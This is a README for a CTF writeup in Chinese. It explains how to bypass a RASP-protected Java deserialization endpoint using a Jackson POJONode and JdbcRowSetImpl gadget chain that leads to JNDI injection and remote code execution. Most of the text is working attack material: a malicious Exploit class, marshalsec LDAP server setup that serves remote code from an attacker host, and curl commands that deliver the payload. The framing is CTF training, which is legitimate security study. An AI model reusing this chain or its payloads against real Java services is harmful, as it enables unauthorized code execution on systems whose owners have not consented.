# 🔓 bypassit — Java 反序列化 + RASP 绕过 Writeup

> CTF Writeup: Jackson POJONode + JdbcRowSetImpl → JNDI 注入，绕过 TemplatesImpl 和 setAccessible0 双重拦截

[![License](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)
![Java](https://img.shields.io/badge/java-8-orange)
![Security](https://img.shields.io/badge/CTF-writeup-red)

---

## 📖 背景

这是一道 Java 反序列化 CTF 题目。目标端点 `POST /bypassIt` 直接使用 `ObjectInputStream.readObject()` 反序列化请求体，但部署了定制 RASP 进行字节码级拦截。

### 防御措施

| 拦截点 | 类/方法 | 行为 |
|--------|---------|------|
| 🚫 | `TemplatesImpl.getStylesheetDOM()` | 直接 `return null` |
| 🚫 | `AccessibleObject.setAccessible0(boolean)` | 直接 `return`（no-op） |

这意味着传统 ysoserial 的 `CommonsCollections` 系列和 `TemplatesImpl` 链全部失效。

---

## 🔬 绕过方案

### 核心思路

找到一个 **不依赖 `TemplatesImpl`、不调用 `setAccessible`** 的 Gadget Chain：

```
BadAttributeValueExpException.readObject()
  → val.toString()    [val = POJONode(JdbcRowSetImpl)]
    → POJONode.toString()
      → Jackson ObjectMapper.writeValueAsString(JdbcRowSetImpl)
        → 调用所有 public getter
          → getDatabaseMetaData()
            → connect()
              → InitialContext.lookup("ldap://...")
                → 💥 RCE
```

### 为什么能绕过？

- ❌ 不涉及 `TemplatesImpl` — 完全不同的入口
- ❌ 不调用 `setAccessible0` — Jackson 通过反射调用 **public getter**，无需 `setAccessible`
- ✅ `JdbcRowSetImpl` 的 `getDatabaseMetaData()` → `connect()` → JNDI lookup 是 JDK 内置行为

---

## 🚀 利用步骤

### 1. 搭建 JNDI/LDAP 服务器

```bash
# 下载 marshalsec
git clone https://github.com/mbechler/marshalsec.git
cd marshalsec && mvn package -DskipTests

# 编写恶意类
cat > Exploit.java << 'EOF'
public class Exploit {
    static {
        try {
            Runtime rt = Runtime.getRuntime();
            Process p = rt.exec(new String[]{"/readflag"});
            java.io.InputStream in = p.getInputStream();
            java.io.BufferedReader reader = new java.io.BufferedReader(
                new java.io.InputStreamReader(in));
            String line;
            while ((line = reader.readLine()) != null) {
                System.out.println(line);
            }
        } catch (Exception e) { e.printStackTrace(); }
    }
}
EOF
javac Exploit.java

# 启动 LDAP 转发
java -cp target/marshalsec.jar marshalsec.jndi.LDAPRefServer \
  "http://YOUR_IP:8000/#Exploit" 1389

# 启动 HTTP 服务
python3 -m http.server 8000
```

### 2. 生成 Payload（GenFinal.java）

```bash
# 在目标服务器上编译运行（拥有完整 Spring + Jackson 依赖）
javac -cp bypassit.jar GenFinal.java
java -cp bypassit.jar:. GenFinal "ldap://YOUR_IP:1389/Exploit"
```

### 3. 发送 Payload

```bash
# base64 解码后发送
cat payload.b64 | base64 -d | curl -X POST \
  http://target:8080/bypassIt \
  -H "Content-Type: application/octet-stream" \
  --data-binary @-
```

---

## 🛡️ 防御绕过总结

```
TemplatesImpl ──🚫── RASP 拦截 ──→ ❌ 失败
CommonsCollections ──🚫── setAccessible0 拦截 ──→ ❌ 失败
Jackson POJONode ──✅── public getter ──→ JNDI ──→ 💥 RCE
```

---

## 📂 文件说明

| 文件 | 用途 |
|------|------|
| `solve.py` | 完整 Writeup + 分析过程 + PoC 代码 |
| `GenFinal.java` | Payload 生成器（Spring MethodInvokeTypeProvider 链） |
| `PwnRemote.java` | 远程利用版 Payload 生成器 |

---

## ⚠️ 免责声明

本项目仅供 CTF 训练和安全研究使用。禁止用于未授权的实际攻击。
